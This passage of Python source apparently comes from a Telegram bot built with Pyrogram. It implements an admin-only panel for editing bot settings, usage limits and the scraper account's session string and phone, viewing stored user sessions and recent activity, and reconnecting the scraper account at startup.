@app.on_message(filters.command("admin", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def admin_cmd(client: Client, message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    text = await _admin_panel_text()
    await message.reply(text, parse_mode=ParseMode.HTML,
                        reply_markup=_admin_main_kb())


@app.on_message(filters.command("restart", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def restart_cmd(client: Client, message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    await message.reply(
        f"<b>{p('bolt')} reconnecting scraper account…</b>",
        parse_mode=ParseMode.HTML)
    await reload_scraper_account()


async def _handle_admin_callback(q: CallbackQuery):
    data = q.data
    try:
        await q.answer()
    except:
        pass

    if data == "adm:main":
        return await q.message.edit_text(await _admin_panel_text(),
            parse_mode=ParseMode.HTML, reply_markup=_admin_main_kb())

    if data == "adm:settings":
        disp = await get_display()
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"✏️ Name ({disp['name']})", callback_data="adm:edit:bot_name")],
            [InlineKeyboardButton(f"✏️ Dev (@{disp['dev_user']})", callback_data="adm:edit:bot_dev_user")],
            [InlineKeyboardButton(f"✏️ Channel", callback_data="adm:edit:bot_channel")],
            [InlineKeyboardButton("⬅️ Back", callback_data="adm:main")],
        ])
        return await q.message.edit_text(
            f"<b>⚙️ Bot Settings</b>\nTap a field to edit.",
            parse_mode=ParseMode.HTML, reply_markup=kb)

    if data == "adm:limits":
        disp = await get_display()
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"Default ({disp['default_limit']})",
                                  callback_data="adm:edit:default_limit")],
            [InlineKeyboardButton(f"Admin ({disp['admin_limit']})",
                                  callback_data="adm:edit:admin_limit")],
            [InlineKeyboardButton("⬅️ Back", callback_data="adm:main")],
        ])
        return await q.message.edit_text(
            f"<b>📊 Limits</b>\nTap to edit.",
            parse_mode=ParseMode.HTML, reply_markup=kb)

    if data == "adm:sessions":
        rows = await db.list_sessions()
        if not rows:
            return await q.message.edit_text(
                f"<b>👥 User Sessions</b>\n\n<i>none</i>",
                parse_mode=ParseMode.HTML, reply_markup=_admin_back_kb())
        lines = []
        for (u_id, phone, fname, uname, created, last) in rows[:20]:
            lines.append(
                f"<b>{u_id}</b> — {esc(fname or '')} "
                f"(@{esc(uname or '—')}) — <code>{esc(phone or '')}</code> "
                f"— used {fmt_ts(last)}")
        text = "<b>👥 User Sessions</b>\n\n" + "\n".join(lines)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"🚪 Drop {r[0]}", callback_data=f"adm:drop:{r[0]}")]
            for r in rows[:10]
        ] + [[InlineKeyboardButton("⬅️ Back", callback_data="adm:main")]])
        return await q.message.edit_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)

    if data.startswith("adm:drop:"):
        target = int(data.split(":")[2])
        await db.delete_session(target)
        await session_manager.drop(target)
        return await q.message.edit_text(
            f"<b>{p('check')} dropped session {target}</b>",
            parse_mode=ParseMode.HTML, reply_markup=_admin_back_kb())

    if data == "adm:activity":
        rows = await db.recent_activity(25)
        if not rows:
            return await q.message.edit_text(
                f"<b>📋 Activity</b>\n\n<i>none</i>",
                parse_mode=ParseMode.HTML, reply_markup=_admin_back_kb())
        lines = []
        for (u_id, uname, action, details, ts) in rows:
            lines.append(
                f"<code>{fmt_ts(ts)}</code> — <b>{esc(action)}</b> — "
                f"{u_id} (@{esc(uname or '—')}) — {esc(details or '')}")
        return await q.message.edit_text(
            "<b>📋 Activity (last 25)</b>\n\n" + "\n".join(lines),
            parse_mode=ParseMode.HTML, reply_markup=_admin_back_kb())

    if data == "adm:scraper":
        sess = await cfg("scraper_session", "")
        phone = await cfg("scraper_phone", SCRAPER_PHONE)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("✏️ Edit Session String", callback_data="adm:edit:scraper_session")],
            [InlineKeyboardButton("✏️ Edit Phone", callback_data="adm:edit:scraper_phone")],
            [InlineKeyboardButton("♻️ Reload", callback_data="adm:reload_scraper")],
            [InlineKeyboardButton("⬅️ Back", callback_data="adm:main")],
        ])
        return await q.message.edit_text(
            f"<b>🔑 Scraper Account</b>\n\n"
            f"{EMOJI['phone']} <b>Phone:</b> <code>{esc(phone or '')}</code>\n"
            f"{EMOJI['key']} <b>Session:</b> "
            f"<code>{'configured' if sess else 'not set'}</code>",
            parse_mode=ParseMode.HTML, reply_markup=kb)

    if data == "adm:reload_scraper":
        await reload_scraper_account()
        return await q.message.edit_text(
            f"<b>{p('check')} reloaded</b>",
            parse_mode=ParseMode.HTML, reply_markup=_admin_back_kb())

    if data.startswith("adm:edit:"):
        field = data.split(":", 2)[2]
        pending_admin[ADMIN_ID] = {"action": "edit", "field": field}
        return await q.message.edit_text(
            f"<b>✏️ Send new value for</b> <code>{esc(field)}</code>\n"
            f"<i>/cancel to abort</i>",
            parse_mode=ParseMode.HTML)


async def _handle_admin_text(message: Message):
    state = pending_admin.get(ADMIN_ID)
    if not state:
        return
    text = message.text.strip()
    if text == "/cancel":
        pending_admin.pop(ADMIN_ID, None)
        return await message.reply(f"<b>{p('check')} cancelled</b>",
                                   parse_mode=ParseMode.HTML)

    if state.get("action") != "edit":
        return

    field = state["field"]
    await db.set(field, text)
    pending_admin.pop(ADMIN_ID, None)
    await message.reply(
        f"<b>{p('check')} {esc(field)} saved</b>\n\n"
        f"<i>Some changes (name/channel/dev) apply immediately to new messages.</i>",
        parse_mode=ParseMode.HTML)

    if field == "scraper_session":
        await reload_scraper_account()


# ═══════════════════════════════════════════════════════════════
# SCRAPER ACCOUNT LOAD
# ═══════════════════════════════════════════════════════════════

async def reload_scraper_account():
    global user
    try:
        if user and user.is_connected:
            await user.disconnect()
    except: pass

    sess = await cfg("scraper_session", "")
    phone = await cfg("scraper_phone", SCRAPER_PHONE)

    try:
        if sess:
            user = Client(SCRAPER_SESSION_NAME, api_id=API_ID, api_hash=API_HASH,
                          session_string=sess, workdir=SESSION_DIR, in_memory=True)
        else:
            user = Client(SCRAPER_SESSION_NAME, api_id=API_ID, api_hash=API_HASH,
                          phone_number=phone, workdir=SESSION_DIR)
        await user.connect()
        logger.info("scraper account connected")
    except Exception as e:
        logger.error(f"scraper account failed: {e}")
        user = None


# ═══════════════════════════════════════════════════════════════
# BOOT
# ═══════════════════════════════════════════════════════════════

async def main():
    await db.init()
    await reload_scraper_account()
    # ensure scraper account is authorized (will prompt for code interactively if needed)
    if user and not await user.get_me():
        await user.start()
    logger.info("X CXS started")
    await app.start()
    await asyncio.Event().wait()  # run forever


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
